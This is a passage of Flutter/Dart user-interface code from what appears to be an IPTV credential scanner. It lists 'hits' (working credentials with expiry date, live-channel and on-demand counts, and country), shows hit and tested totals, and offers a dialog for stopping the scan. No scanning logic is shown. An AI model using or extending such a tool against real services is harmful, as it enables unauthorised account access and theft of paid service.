            const SizedBox(height: 5),
            Text(cred, style: const TextStyle(color: Colors.white, fontWeight: FontWeight.bold, fontSize: 13, fontFamily: 'monospace'), overflow: TextOverflow.ellipsis),
            const SizedBox(height: 2),
            Row(children: [
              Text('⏳ Expire: ${hit['exp'] ?? '?'}  •  📺 ${hit['live'] ?? '0'}  🎬 ${hit['vod'] ?? '0'}',
                  style: const TextStyle(color: Colors.white54, fontSize: 10)),
              if ((hit['country'] ?? '').toString().isNotEmpty) ...[
                const SizedBox(width: 6),
                Text('${hit['country']}', style: const TextStyle(fontSize: 10)),
              ],
            ]),
          ]),
        );
      },
    )),   // end Expanded + ListView
    ]);   // end Column of _buildHitsTab
  }

  Widget _statBox(String label, String value, Color color) => Expanded(
    child: Column(children: [
      Text(value, style: TextStyle(color: color, fontWeight: FontWeight.bold, fontSize: 13)),
      Text(label, style: const TextStyle(color: Colors.white38, fontSize: 8)),
    ]),
  );

  Future<bool> _confirmStop() async {
    final res = await showDialog<bool>(
      context: context,
      builder: (_) => AlertDialog(
        backgroundColor: Colors.grey[900],
        title: Text(t('md_stop_scan_q'), style: const TextStyle(color: Colors.redAccent)),
        content: Text(t('md_hits_summary').replaceAll('%1', '$_totalHits').replaceAll('%2', '$_totalTested'), style: const TextStyle(color: Colors.white)),
        actions: [
          TextButton(onPressed: () => Navigator.pop(context, false), child: Text(t('continue_scan'), style: const TextStyle(color: Colors.cyan))),
          ElevatedButton(
            style: ElevatedButton.styleFrom(backgroundColor: Colors.red),
            onPressed: () { _isScanning = false; Navigator.pop(context, true); },
            child: Text(t('md_stop'), style: const TextStyle(color: Colors.white)),
          ),
        ],
      ),
    );
    return res ?? false;
  }
}
